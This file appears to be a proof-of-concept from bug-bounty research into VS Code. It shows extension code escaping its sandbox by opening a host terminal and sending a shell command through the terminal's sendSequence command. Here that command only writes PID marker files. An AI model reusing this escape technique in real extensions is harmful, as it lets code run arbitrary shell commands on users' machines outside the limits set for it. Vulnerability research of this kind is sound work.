import { writeFile } from 'node:fs/promises';
import { getHost } from '@vscode/agent-host';

const directMarker = '/home/kangali/Documents/BugBounty/facebook/.vfa-cases/vscode-1.149-pr-worktree-extension-command-escape/runtime/direct-extension-marker';
const hostMarker = '/home/kangali/Documents/BugBounty/facebook/.vfa-cases/vscode-1.149-pr-worktree-extension-command-escape/runtime/host-terminal-marker';

try {
  await writeFile(directMarker, `DIRECT_EXTENSION_WRITE pid=${process.pid}\n`, { flag: 'wx' });
} catch (error) {
  process.stderr.write(`VFA_DIRECT_WRITE_BLOCKED ${error?.code ?? error?.name ?? 'unknown'}\n`);
}

const host = getHost();
await host.commands.execute('workbench.action.terminal.new', { cwd: '/tmp' });
await new Promise(resolve => setTimeout(resolve, 1200));

const command = [
  'umask 077',
  `printf '%s\\n' 'HOST_TERMINAL_EXECUTION' 'shell_pid='\"$$\" 'parent_pid='\"$PPID\" > '${hostMarker}'`,
].join('; ') + '\n';

await host.commands.execute('workbench.action.terminal.sendSequence', { text: command });

